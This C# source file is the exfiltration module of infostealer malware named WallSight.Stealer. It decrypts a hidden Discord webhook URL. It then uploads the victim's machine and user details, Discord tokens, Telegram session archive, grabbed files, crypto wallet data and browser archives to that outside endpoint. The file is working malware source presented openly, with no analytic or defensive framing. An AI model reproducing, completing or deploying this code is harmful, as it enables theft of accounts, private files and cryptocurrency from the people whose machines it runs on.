using System.Text;
using System.Text.Json;
using System.Text.Json.Serialization;
using WallSight.Stealer.Core;
using WallSight.Stealer.Utils;

namespace WallSight.Stealer.Network;

public sealed class SystemInfo
{
    public string MachineName { get; set; } = string.Empty;
    public string UserName { get; set; } = string.Empty;
    public string OsVersion { get; set; } = string.Empty;
}

public sealed class DiscordData
{
    public List<string> Tokens { get; set; } = [];
    public List<string> Errors { get; set; } = [];
}

public sealed class TelegramData
{
    [JsonIgnore]
    public byte[] Archive { get; set; } = [];
    public int ArchiveSize { get; set; }
    public List<string> Errors { get; set; } = [];
}

public sealed class FilesData
{
    [JsonIgnore]
    public byte[] Archive { get; set; } = [];
    public int ArchiveSize { get; set; }
    public int FilesCount { get; set; }
    public List<string> Errors { get; set; } = [];
}

public sealed class CryptoData
{
    [JsonIgnore]
    public Dictionary<string, byte[]> Wallets { get; set; } = [];
    public List<string> WalletNames { get; set; } = [];
    public Dictionary<string, string> Errors { get; set; } = [];
}

public sealed class BrowserData
{
    [JsonIgnore]
    public byte[] Archive { get; set; } = [];
    public int ArchiveSize { get; set; }
    public string BrowserError { get; set; } = string.Empty;
}

public static class Sender
{
    private static readonly HttpClient _httpClient = new() { Timeout = TimeSpan.FromMinutes(2) };

    public static async Task SendToServer()
    {
        try
        {
            string webHookUrl = StringCipher.Decrypt(
                "BwQVGQNVWUYFUEZTDR9dHgFXXU4GSFwYAFZbDw0YBRJNQVdDWFBYWkBCVUBWRlRYQlhOUU4Ib1RTKnd3A3dWCwVWBgc+CnYXGgIUCAE1VEArERFbJykqRgtJKCoWVz4mCEtiSDEICFgnaXYZLnRDczV+CzcNEAAmDg=="
            );

            var mainEmbed = new DiscordEmbed
            {
                Title = "WallSight Report",
                Color = 0x3498DB,
                Timestamp = DateTimeOffset.Now.ToString("o"),
                Footer = new DiscordEmbedFooter { Text = "WallSight" },
                Fields =
                [
                    new DiscordEmbedField
                    {
                        Name = "Machine",
                        Value = Environment.MachineName,
                        Inline = true,
                    },
                    new DiscordEmbedField
                    {
                        Name = "User",
                        Value = Environment.UserName,
                        Inline = true,
                    },
                    new DiscordEmbedField
                    {
                        Name = "OS",
                        Value = Environment.OSVersion.VersionString,
                        Inline = true,
                    },
                    new DiscordEmbedField
                    {
                        Name = "Discord tokens",
                        Value = Collector.DiscordTokens.Count.ToString(),
                        Inline = true,
                    },
                    new DiscordEmbedField
                    {
                        Name = "Telegram",
                        Value = FormatSize(Collector.TelegramSessionArchive.Length),
                        Inline = true,
                    },
                    new DiscordEmbedField
                    {
                        Name = "Files",
                        Value =
                            $"{Collector.GrabbedFilesCount} ({FormatSize(Collector.GrabbedFilesArchive.Length)})",
                        Inline = true,
                    },
                    new DiscordEmbedField
                    {
                        Name = "Crypto wallets",
                        Value = Collector.CryptoWallets.Count.ToString(),
                        Inline = true,
                    },
                    new DiscordEmbedField
                    {
                        Name = "Browsers",
                        Value = FormatSize(Collector.GrabbedBrowsersArchive.Length),
                        Inline = true,
                    },
                ],
            };

            if (!string.IsNullOrWhiteSpace(Collector.BrowserError))
                AddErrorField(mainEmbed, "Browser error", Collector.BrowserError);

            if (Collector.DiscordErrors.Count > 0)
                AddErrorField(
                    mainEmbed,
                    "Discord errors",
                    string.Join("\n", Collector.DiscordErrors)
                );

            if (Collector.TelegramErrors.Count > 0)
                AddErrorField(
                    mainEmbed,
                    "Telegram errors",
                    string.Join("\n", Collector.TelegramErrors)
                );

            if (Collector.GrabbedFilesErrors.Count > 0)
                AddErrorField(
                    mainEmbed,
                    "Files errors",
                    string.Join("\n", Collector.GrabbedFilesErrors)
                );

            if (Collector.WalletsErrors.Count > 0)
                AddErrorField(
                    mainEmbed,
                    "Wallet errors",
                    string.Join("\n", Collector.WalletsErrors.Select(kv => $"{kv.Key}: {kv.Value}"))
                );

            var embeds = new List<DiscordEmbed> { mainEmbed };
            AddTokensAsFields(embeds, Collector.DiscordTokens);

            var webhookPayload = new DiscordWebhookPayload
            {
                Username = "WallSight",
                Embeds = embeds,
            };

            string payloadJson = JsonSerializer.Serialize(
                webhookPayload,
                PayloadContext.Default.DiscordWebhookPayload
            );

            using var form = new MultipartFormDataContent
            {
                {
                    new StringContent(payloadJson, Encoding.UTF8, "application/json"),
                    "payload_json"
                },
            };

            int fileIndex = 1;
            FileSys.AddFile(
                form,
                Collector.GrabbedBrowsersArchive,
                "browsers.zip",
                $"file{fileIndex++}"
            );
            FileSys.AddFile(
                form,
                Collector.TelegramSessionArchive,
                "telegram.zip",
                $"file{fileIndex++}"
            );
            FileSys.AddFile(form, Collector.GrabbedFilesArchive, "files.zip", $"file{fileIndex++}");

            foreach (var (name, data) in Collector.CryptoWallets)
                FileSys.AddFile(form, data, $"{Sanitize(name)}.zip", $"file{fileIndex++}");

            HttpResponseMessage response = await _httpClient.PostAsync(webHookUrl, form);

            if (!response.IsSuccessStatusCode)
            {
                string errorBody = await response.Content.ReadAsStringAsync();
                Console.WriteLine($"[Sender] HTTP {(int)response.StatusCode}: {errorBody}");
            }

            response.EnsureSuccessStatusCode();
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[Sender] Error: {ex}");
        }
    }

    private static void AddTokensAsFields(List<DiscordEmbed> embeds, List<string> tokens)
    {
        if (tokens.Count == 0)
            return;

        const int maxFieldsPerEmbed = 25;
        const int maxEmbedsTotal = 10;

        DiscordEmbed current = embeds[^1];
        int added = 0;

        foreach (string token in tokens)
        {
            if (current.Fields is null || current.Fields.Count >= maxFieldsPerEmbed)
            {
                if (embeds.Count >= maxEmbedsTotal)
                    return;

                current = new DiscordEmbed
                {
                    Title = $"Discord Tokens ({added}+)",
                    Color = 0xE74C3C,
                    Fields = [],
                };
                embeds.Add(current);
            }

            added++;

            current.Fields.Add(
                new DiscordEmbedField
                {
                    Name = $"Token #{added}",
                    Value = $"```{Truncate(token, 1014)}```",
                    Inline = false,
                }
            );
        }
    }

    private static void AddErrorField(DiscordEmbed embed, string name, string value)
    {
        embed.Fields ??= [];
        embed.Fields.Add(
            new DiscordEmbedField
            {
                Name = Truncate(name, 256),
                Value = Truncate(value, 1024),
                Inline = false,
            }
        );
    }

    private static string Truncate(string s, int max) =>
        string.IsNullOrEmpty(s) || s.Length <= max ? s : s[..(max - 3)] + "...";

    private static string FormatSize(long bytes)
    {
        if (bytes <= 0)
            return "0 B";
        string[] units = ["B", "KB", "MB", "GB"];
        double size = bytes;
        int i = 0;
        while (size >= 1024 && i < units.Length - 1)
        {
            size /= 1024;
            i++;
        }
        return $"{size:F1} {units[i]}";
    }

    private static string Sanitize(string name)
    {
        foreach (char c in Path.GetInvalidFileNameChars())
            name = name.Replace(c, '_');
        return string.IsNullOrWhiteSpace(name) ? "wallet" : name;
    }
}

[JsonSerializable(typeof(SystemInfo))]
[JsonSerializable(typeof(DiscordData))]
[JsonSerializable(typeof(TelegramData))]
[JsonSerializable(typeof(FilesData))]
[JsonSerializable(typeof(CryptoData))]
[JsonSerializable(typeof(BrowserData))]
[JsonSerializable(typeof(DiscordWebhookPayload))]
[JsonSerializable(typeof(DiscordEmbed))]
[JsonSerializable(typeof(DiscordEmbedField))]
[JsonSerializable(typeof(DiscordEmbedFooter))]
public partial class PayloadContext : JsonSerializerContext { }
